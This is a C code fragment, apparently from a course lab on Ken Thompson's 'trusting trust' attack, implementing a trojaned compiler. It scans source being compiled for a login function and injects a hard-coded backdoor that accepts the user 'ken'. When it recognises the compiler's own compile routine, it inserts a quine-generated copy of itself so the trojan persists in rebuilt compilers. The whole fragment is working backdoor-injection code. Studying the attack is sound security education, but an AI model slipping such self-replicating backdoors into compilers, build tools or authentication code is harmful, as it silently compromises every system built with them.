#include <stdio.h>
#include <stdlib.h>

// attack strings copied from trojan-compiler.c :) 
static char login_sig[] = "int login(char *user) {";
static char login_attack[] = "if(strcmp(user, \"ken\") == 0) return 1;";

// The compile attack strings copied from trojan-compiler.c :) 
static char compile_sig[] =
            "static void compile(char *program, char *outname) {\n"
            "    FILE *fp = fopen(\"./temp-out.c\", \"w\");\n"
            "    assert(fp);\n"
            "    fprintf(fp, \"%s\", program);"
            ;

char *login_pos = strstr(program, login_sig);
char *compile_pos = strstr(program, compile_sig);

if (login_pos != NULL) {
    // inject login attack (same as part 2) 
    char *after_sig = login_pos + strlen(login_sig);
    fwrite(program, 1, after_sig - program, fp);
    fprintf(fp, "\n    %s\n", login_attack);
    fprintf(fp, "%s", after_sig);
} else if (compile_pos != NULL) {
    char *assert_sig = "assert(fp);";
    char *insert_pos = strstr(compile_pos, assert_sig);
    insert_pos += strlen(assert_sig);
    fwrite(program, 1, insert_pos - program, fp);    
    // Copy the code in step1/quine-gen.c exactly :) 
    fprintf(fp, "\nchar prog[] = {\n");
    for (int i = 0; prog[i]; i++)
        fprintf(fp, "\t%d, %c", prog[i], (i+1)%8==0 ? '\n' : ' ');
    fprintf(fp, "0 };\n");

    for (int i = 0; prog[i]; i++)
        fprintf(fp, "%c", prog[i]);
    
    // Skip the original fprintf line and continue from after_sig
    char *after_sig = compile_pos + strlen(compile_sig);
    fprintf(fp, "%s", after_sig);
} else {
    // write as normal
    fprintf(fp, "%s", program);
}
